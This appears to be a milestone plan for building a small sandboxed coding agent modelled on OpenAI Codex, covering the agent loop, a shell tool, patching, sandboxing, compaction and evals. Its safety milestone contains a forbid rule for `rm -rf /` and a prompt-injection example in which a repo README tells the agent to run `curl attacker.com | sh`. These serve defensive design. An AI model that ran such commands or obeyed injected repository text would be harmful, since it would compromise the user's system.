# mini-codex — the replication project

> Build a working, sandboxed, terminal coding agent from scratch in ~8 weeks, one milestone at a time,
> using OpenAI Codex (`codex-rs/`) as the reference implementation. Every milestone gives you a
> demo, a test suite, and an interview talking point.

The point is not to clone Codex line for line. You rebuild **the load-bearing ideas** in a small
codebase you can draw on a whiteboard and defend in an interview. By the end you will have:

- a repo you can link on your resume (`mini-codex`), with tests, docs, and a benchmark table
- first-hand answers to "how would you build Codex, Claude Code or opencode?"
- numbers from your own experiments: pass rate, tokens per task, cache hit rate, cost, latency

---

## 0. Ground rules

| Decision | Default | Why | Stretch |
|---|---|---|---|
| Language | **Python 3.12 + asyncio** | You iterate fast, it reads well in interviews, and the SDKs are first-class | Port the hot path (exec, patch) to Rust in M12 |
| Model API | Any **OpenAI-compatible** endpoint (OpenAI Responses or Chat Completions, Anthropic via an adapter, or local vLLM/Ollama) | Building a provider abstraction is itself a lesson (M2) | Native Responses API with `previous_response_id` |
| Package layout | `src/minicodex/…` + `tests/` + `pyproject.toml` (uv) | Standard | — |
| Test discipline | Every milestone ships with **acceptance tests that run without a network**, using a scripted fake model | Agent code without deterministic tests is unreviewable, and Codex does this too (`core/tests/`, mock SSE servers) | Record/replay real traces |
| Repo | Separate GitHub repo `mini-codex` (not inside this fork) | Clean resume artifact | — |

**The fake model is your most important test tool.** Build it in M1: a `ScriptedModel` that
replays a list of canned responses (text, tool calls, stream deltas, errors). Codex's integration
tests do the same with a mock Responses server (look at `codex-rs/core/tests/` and
`codex-rs/core/tests/common/`).

---

## 1. Target architecture

```mermaid
flowchart LR
  subgraph Surfaces
    CLI[cli.py<br/>REPL / one-shot]
    EXEC[exec mode<br/>--json JSONL events]
    SRV[app-server<br/>JSON-RPC over stdio]
  end
  subgraph Core
    Q[(Submission queue<br/>Op)] --> S[Session]
    S --> T[Turn loop]
    T --> CM[Context manager<br/>history + injections]
    T --> MC[Model client<br/>streaming + retry]
    T --> TR[Tool router]
    T --> CP[Compactor]
    S --> E[(Event queue<br/>Event)]
    S --> RO[(Rollout JSONL<br/>persistence)]
  end
  subgraph Tools
    TR --> SH[shell / exec_command]
    TR --> AP[apply_patch]
    TR --> PL[update_plan]
    TR --> MCP[MCP client tools]
    TR --> SUB[spawn_agent]
  end
  subgraph Safety
    SH --> POL[Exec policy<br/>allow/prompt/forbid]
    POL --> APR[Approval flow]
    APR --> SBX[Sandbox<br/>bwrap / docker]
  end
  CLI --> Q
  EXEC --> Q
  SRV --> Q
  E --> CLI
  E --> EXEC
  E --> SRV
```

**Codex mapping** (open each file once you've built the equivalent):

| mini-codex module | Codex reference |
|---|---|
| `protocol.py` (Op / Event) | `codex-rs/protocol/src/protocol.rs` (`enum Op` ~L701, `enum EventMsg` ~L1543) |
| `session.py`, `turn.py` | `codex-rs/core/src/session/session.rs`, `session/turn.rs`, `tasks/regular.rs` |
| `context.py` | `codex-rs/core/src/context_manager/history.rs`, `normalize.rs` |
| `model_client.py` | `codex-rs/core/src/client.rs`, `responses_retry.rs`, `codex-rs/codex-api` |
| `compact.py` | `codex-rs/core/src/compact.rs`, `tasks/compact.rs`, `prompts/templates/compact/` |
| `tools/router.py` | `codex-rs/core/src/tools/router.rs`, `registry.rs`, `parallel.rs`, `orchestrator.rs` |
| `tools/shell.py` | `codex-rs/core/src/tools/handlers/unified_exec*`, `core/src/exec.rs` |
| `tools/apply_patch.py` | `codex-rs/apply-patch/src/parser.rs`, `seek_sequence.rs`, `core/assets/tools/apply_patch.lark` |
| `safety/policy.py` | `codex-rs/execpolicy`, `core/src/exec_policy.rs`, `core/src/safety.rs` |
| `safety/sandbox.py` | `codex-rs/linux-sandbox`, `codex-rs/sandboxing`, `docs/sandbox.md` |
| `rollout.py` | `codex-rs/rollout`, `core/src/session/rollout_reconstruction.rs` |
| `mcp_client.py` | `codex-rs/rmcp-client`, `core/src/mcp_tool_call.rs` |
| `agents.py` (sub-agents) | `codex-rs/core/src/agent/`, `thread_manager.rs`, `tools/handlers/multi_agents*.rs` |
| `server.py` | `codex-rs/app-server`, `app-server-protocol` |

Deep dives for each row: `../codex-deep-dives/`.

---

## 2. Milestones

Each milestone has: **Goal → What to build → Codex reading → Acceptance tests → Deliverable → Interview angle.**
The time estimates assume about 2 focused hours a day. The daily breakdown is in `../daily/syllabus.md`.

### M0 — Environment and baseline (Days 1–2)
**Goal:** Codex builds and runs locally, and you've used it on a real task while watching what it does.
- Build Codex: `cd codex-rs && cargo build -p codex-cli` (or install the release binary).
- Run `codex exec --json "<task>"` on a toy repo and save the JSONL. That file is your first look at the event protocol.
- Find where the rollout file lands (`~/.codex/sessions/...`) and read one end to end.
- Scaffold `mini-codex`: `uv init`, `pytest`, `ruff`, CI (GitHub Actions).

**Acceptance:** `pytest` passes on an empty suite, and the rollout and JSONL samples are committed under `docs/samples/`.
**Deliverable:** `docs/codex-observations.md`. List 10 things you noticed (tool names, how plans show up, when approvals fire, how output is truncated).
**Interview angle:** "I started by instrumenting the reference system before writing code."

### M1 — The minimal agent loop (Days 3–5)
**Goal:** A ReAct-style loop. Call the model, run any tool calls, append the results, repeat until the model answers in plain text.
- `protocol.py`: dataclasses `UserInput`, `Interrupt`, `Shutdown` (Ops) and `TurnStarted`, `AgentMessageDelta`, `ToolCallBegin/End`, `TurnComplete`, `Error` (Events).
- `session.py`: one asyncio task reads `Op`s from a queue and pushes `Event`s to another queue. **This queue pair is the whole architecture. Get it right.**
- `turn.py`: `while True: resp = model(history, tools); history += resp.items; if no tool calls: break; history += run_tools(...)`.
- `ScriptedModel` plus a single `echo` tool.

**Acceptance tests:**
1. A scripted model that returns `tool_call(echo, "hi")` and then `text("done")` produces this event sequence exactly: `TurnStarted, ToolCallBegin, ToolCallEnd, AgentMessage, TurnComplete`.
2. History holds the tool output, correctly paired by `call_id`, before the second model call.
3. A `max_turn_steps` guard stops a model that never stops calling tools.
4. `Interrupt` sent mid-turn cancels the running tool and emits `TurnAborted` within 200ms.

**Deliverable:** `minicodex "say hi"` works against a real model.
**Interview angle:** Why decouple submissions from events (multiple frontends, backpressure, testability)? Why must every `function_call` get a matching `function_call_output`, and what does the API do if one is missing?

### M2 — Model client: streaming, retries, providers (Days 6–8)
**Goal:** A production-grade model client.
- SSE streaming parser written by you (no SDK). It handles `data:` framing, multi-line events, and `[DONE]`.
- Assemble streamed tool-call arguments incrementally. Emit `AgentMessageDelta` events as tokens arrive.
- Retries: exponential backoff with full jitter, honor `Retry-After`, and set a max attempts value. Retry 429, 5xx and dropped streams. Do **not** retry 400s.
- A `Provider` protocol with two adapters (OpenAI Responses or Chat, and one more: Anthropic Messages or Ollama).

**Acceptance:** Feed the parser recorded SSE fixtures. Simulated mid-stream disconnects trigger a retry and never produce duplicate output events. A 429 with `Retry-After: 2` waits about 2s (use a fake clock).
**Codex reading:** `core/src/client.rs`, `responses_retry.rs`, `codex-rs/codex-api`, `codex-rs/model-provider-info`.
**Interview angle:** Is retrying a stream safe once you've emitted partial output to the user? (Codex's answer is a deep-dive topic in `02-model-client-and-streaming.md`.)

### M3 — Tools v1: shell with real-world hygiene (Days 9–11)
**Goal:** A `shell` tool you'd trust on your own machine.
- `asyncio.create_subprocess_exec` with an argv list. Never use `shell=True` with string interpolation. If the model sends a string, run it as `["bash", "-lc", cmd]` deliberately and know why.
- Timeouts (kill the whole process group), cwd, an env allowlist.
- **Output truncation.** Keep the head and tail (e.g. the first 128 lines plus the last 128) and add a `[... N lines omitted ...]` marker. Cap total bytes.
- Report the exit code and duration in a structured output format.
- Optional: a PTY mode plus `write_stdin` for interactive programs (Codex's `exec_command`/`write_stdin` pair).

**Acceptance:** `sleep 100` with `timeout=1` returns in under 1.5s with `timed_out=true`, and no orphan processes remain (`pgrep`). 10MB of output yields fewer than 16KB of output to the model, including head, tail and the marker. Non-UTF-8 bytes don't crash the loop.
**Codex reading:** `core/src/tools/handlers/unified_exec*`, `core/src/exec.rs`, `core/src/unified_exec/`.
**Interview angle:** Why head+tail rather than head only? (Errors are usually at the end, and the command echo is at the start.)

### M4 — File editing: apply_patch (Days 12–14)
**Goal:** Implement Codex's patch format. It is the most "Codex-specific" idea and a great interview topic.
```
*** Begin Patch
*** Update File: src/app.py
@@ def main():
-    print("hello")
+    print("hello, world")
*** End Patch
```
- Parse the grammar in `codex-rs/core/assets/tools/apply_patch.lark`: Add, Delete, Update, Move, and `@@` context anchors.
- **Fuzzy context matching** like `apply-patch/src/seek_sequence.rs`: try an exact match, then ignore trailing whitespace, then ignore all surrounding whitespace, then normalize Unicode punctuation.
- Make it atomic: validate every hunk before writing any file.
- Add `read_file` or `view` and `list_dir` tools only if your shell tool isn't enough. Decide, then defend the choice.

**Acceptance:** Port 10+ scenarios from `codex-rs/apply-patch/tests/fixtures/scenarios/` into pytest. A patch with one bad hunk leaves the filesystem untouched. A whitespace-drifted context still applies.
**Interview angle:** Compare patch formats. Unified diff needs line numbers, which models get wrong. Search/replace (Aider, Claude Code's `Edit`) needs unique matches. Whole-file rewrite is token-expensive. Codex's format is context-anchored and has no line numbers. Why does Codex expose it as a *freeform grammar-constrained* tool instead of JSON? (No JSON escaping of code, and constrained decoding guarantees the output parses.)

### M5 — Safety: exec policy, approvals, sandbox (Days 15–18)
**Goal:** Defense in depth, in three layers.
1. **Policy:** a rule engine over argv prefixes, e.g. `allow ["git","status"]`, `prompt ["git","push"]`, `forbid ["rm","-rf","/"]`. Canonicalize `bash -lc "..."` by parsing simple scripts into argv with `shlex` or tree-sitter-bash, and treat anything you can't parse as unknown.
2. **Approval:** the modes `untrusted | on-request | never`. An approval is a request/response pair over the Op/Event queues (`ExecApprovalRequest` → `Op.ExecApproval{decision}`), with "approve for session" caching.
3. **Sandbox:** run commands under `bwrap` on Linux: read-only bind of `/`, a writable bind of the workspace, `--unshare-net`, and `--die-with-parent`. Fall back to Docker. Provide `read-only`, `workspace-write` and `danger-full-access` modes.
- Escalation: if a sandboxed command fails with what looks like a sandbox denial, ask the user to rerun it unsandboxed. Codex does this.

**Acceptance:** `curl example.com` fails inside the sandbox in workspace-write mode. `touch ~/x` fails and `touch ./x` succeeds. A `forbid` rule blocks even in `never` mode. The approval round-trip works through the event queue in a test.
**Codex reading:** `docs/sandbox.md`, `docs/execpolicy.md`, `codex-rs/execpolicy`, `codex-rs/linux-sandbox`, `core/src/safety.rs`, `core/src/tools/approvals.rs`.
**Interview angle:** Prompt injection threat model. A README in the repo tells the agent to `curl attacker.com | sh`. Which layer stops it? (The policy might, the sandbox's network-off will, and an LLM reviewer like Codex's *guardian* is a probabilistic extra layer, never the only one.)

### M6 — Context engineering: instructions, AGENTS.md, env context (Days 19–21)
**Goal:** Build the prompt the way Codex does: stable prefix first, volatile content last.
- Layout: `[system/base instructions] [tool specs] [developer instructions] [AGENTS.md chain] [environment_context: cwd, shell, sandbox, date] [history…]`.
- AGENTS.md discovery from the git root down to the cwd, with merge order and size caps (`core/src/agents_md.rs`, `docs/agents_md.md`).
- `update_plan` tool: a todo list the model maintains, rendered by the UI.
- Count tokens per segment and log a per-request token breakdown.

**Acceptance:** Given the same history, two consecutive requests share a byte-identical prefix (test this). This is what makes prompt caching work. AGENTS.md precedence is tested with nested dirs.
**Interview angle:** Prompt-cache-aware layout. Why is mutating anything early in the prompt (like a timestamp in the system prompt) an expensive mistake? (See `../infra/02-api-layer-for-agents.md`.)

### M7 — Compaction and long sessions (Days 22–24)
**Goal:** Sessions that outlive the context window.
- Track `tokens_used` from API usage fields. When it reaches more than X% of the window, run a **compaction turn**: ask the model to summarize the task state using a handoff-style prompt (see `codex-rs/prompts/templates/compact/`), then replace history with `[initial context] + [recent user messages] + [summary]`.
- Keep recent tool outputs that are still in use (Codex has `compact_retained_tool_outputs.rs`). Truncate old tool outputs first, since that's the cheap win.
- Handle a context-overflow error from the API: compact and retry once.

**Acceptance:** A scripted 200-step session never sends more than N tokens. A summary survives a resume. Overflow triggers exactly one compaction and a retry.
**Interview angle:** Compare compaction, sliding window, RAG over history, and sub-agent isolation. What gets lost in a summary, and how do you measure it? (Run an eval with and without compaction.)

### M8 — Persistence, resume, fork (Days 25–26)
**Goal:** Every session writes an append-only JSONL **rollout** (`session_meta`, each response item, each event of interest). `minicodex resume <id>` reconstructs history, and `fork` branches from item N.
**Acceptance:** Kill -9 mid-turn, then resume. History is consistent: no orphan `function_call` without an output, and you synthesize "aborted" outputs. Codex has logic for this, so find it in `rollout_reconstruction.rs`.
**Interview angle:** Event sourcing for agents. Why append-only JSONL beats a mutable DB row for crash safety and debugging.

### M9 — Evaluation harness (Days 27–30)
**Goal:** Turn "it seems to work" into numbers.
- `mini-bench`: 15–25 tasks in tiny repos. Each task has a `setup.sh`, a natural-language `task.md`, and a hidden `check.sh` (pytest) that decides pass or fail. Mix bug fixes, feature adds, refactors, "make the failing test pass", and one prompt-injection trap task.
- The runner executes each task N times in a fresh temp dir or container and records pass/fail, steps, tokens (input, cached, output), cost, wall time, and tool-call histogram.
- Report pass@1, pass@k, pass^k, and median tokens. Write it to `results/<date>.md`.
- Run ablations: patch tool vs. whole-file write, with vs. without AGENTS.md, compaction threshold, model A vs. model B.

**Acceptance:** One command runs the whole suite in parallel. Results are reproducible within noise, and the report shows confidence intervals or at least N.
**Interview angle:** This is the single most valuable milestone for interviews. "I changed X and pass rate went from 52% to 68% at 0.8× the tokens" is the story hiring managers want. Read `../infra/04-evals-observability-and-rl-environments.md`.

### M10 — Extensibility: MCP client, hooks, skills (Days 31–34)
**Goal:** Turn the agent into a platform.
- MCP client over stdio using JSON-RPC 2.0, written by hand first and then with the official SDK: `initialize`, `tools/list`, `tools/call`. Namespace the tools (`mcp__server__tool`) and require approval by default.
- Build a tiny MCP server (e.g. `sqlite-query`) and connect it.
- Hooks: `pre_tool_use` and `post_tool_use` shell hooks configured in TOML. They can block or modify a call.
- Skills: a folder of `SKILL.md` files. Only name and description are in context, and the body is loaded on demand. This is progressive disclosure; see `docs/skills.md`.

**Acceptance:** Tool listing includes MCP tools. An MCP server crash leaves the session alive with the error surfaced. A pre-tool hook can veto `rm`.
**Interview angle:** MCP's design (capability negotiation, transports), the tool-count explosion problem (Codex has `tool_search` / deferred loading), and the token cost of tool specs.

### M11 — Sub-agents and orchestration (Days 35–37)
**Goal:** `spawn_agent(task, role)` creates a child session with its **own context window**, a restricted toolset and a budget. It returns only a summary to the parent. Add a `wait`/`send` pair to talk to it.
- Choose between a fresh context and a forked one (copy of parent history). Codex supports both (`SpawnAgentForkMode`).
- Cap depth and concurrency. Propagate cancellation from parent to children.

**Acceptance:** On a task that needs exploring 3 directories, the parent spends fewer tokens with sub-agents than without. Measure it with M9. Killing the parent kills the children.
**Codex reading:** `core/src/agent/`, `thread_manager.rs`, `tools/handlers/multi_agents_v2*`, `codex-rs/agent-roles`.
**Interview angle:** When multi-agent helps (parallel read-heavy exploration, context isolation) and when it hurts (write conflicts, lost context, cost). Cite "Don't build multi-agents" and Anthropic's multi-agent research write-up (`../landscape/03-…`).

### M12 — Surfaces and capstone (Days 38–40)
Pick **two**:
- **app-server:** JSON-RPC over stdio (`thread/start`, `turn/start`, notifications) so a VS Code extension or web UI could drive your agent. Mirrors `codex-rs/app-server`.
- **TUI:** a Textual or Rich UI with streaming, diff rendering and approval prompts.
- **Rust port:** rewrite `apply_patch` or `shell` as a Rust binary called from Python, then compare with Codex's crate.
- **Cloud mode:** run tasks async in Docker, push a branch, open a PR via `gh` (see `../infra/05-…` scenario (a)).
- **Browser tool:** a Playwright-backed `browser` tool exposed via MCP (`../landscape/02-…`).

**Capstone deliverables:** a README with an architecture diagram, the benchmark table, and a 3-minute demo video or GIF. Then write `DESIGN.md` covering the 10 decisions you made, the alternatives you rejected and why. That doc is your interview script.

---

## 3. Suggested repo layout

```
mini-codex/
├── pyproject.toml
├── src/minicodex/
│   ├── protocol.py        # Op / Event / ResponseItem types
│   ├── session.py         # submission loop, approvals, state
│   ├── turn.py            # the agent loop
│   ├── context.py         # history, normalization, prompt assembly
│   ├── compact.py
│   ├── model_client.py    # providers, SSE, retries
│   ├── rollout.py
│   ├── tools/{router,shell,apply_patch,plan,mcp,agents}.py
│   ├── safety/{policy,sandbox,approval}.py
│   ├── surfaces/{cli,exec_json,server}.py
│   └── config.py
├── tests/
│   ├── fakes/scripted_model.py
│   ├── fixtures/sse/*.txt
│   └── test_*.py
├── bench/tasks/<task-id>/{setup.sh,task.md,check.sh}
├── results/
├── DESIGN.md
└── docs/
```

## 4. Progress checklist

Copy into `mini-codex/PROGRESS.md` and tick as you go:

- [ ] M0 env + observations
- [ ] M1 loop + scripted model + interrupt
- [ ] M2 streaming + retries + 2 providers
- [ ] M3 shell with timeout/truncation/process-group kill
- [ ] M4 apply_patch with fuzzy matching, atomic
- [ ] M5 policy + approvals + bwrap sandbox
- [ ] M6 prompt layout + AGENTS.md + plan tool + cache-stable prefix test
- [ ] M7 compaction + overflow recovery
- [ ] M8 rollout + resume + fork
- [ ] M9 mini-bench + report + 2 ablations
- [ ] M10 MCP client/server + hooks + skills
- [ ] M11 sub-agents with budgets
- [ ] M12 two surfaces/capstones + DESIGN.md + demo
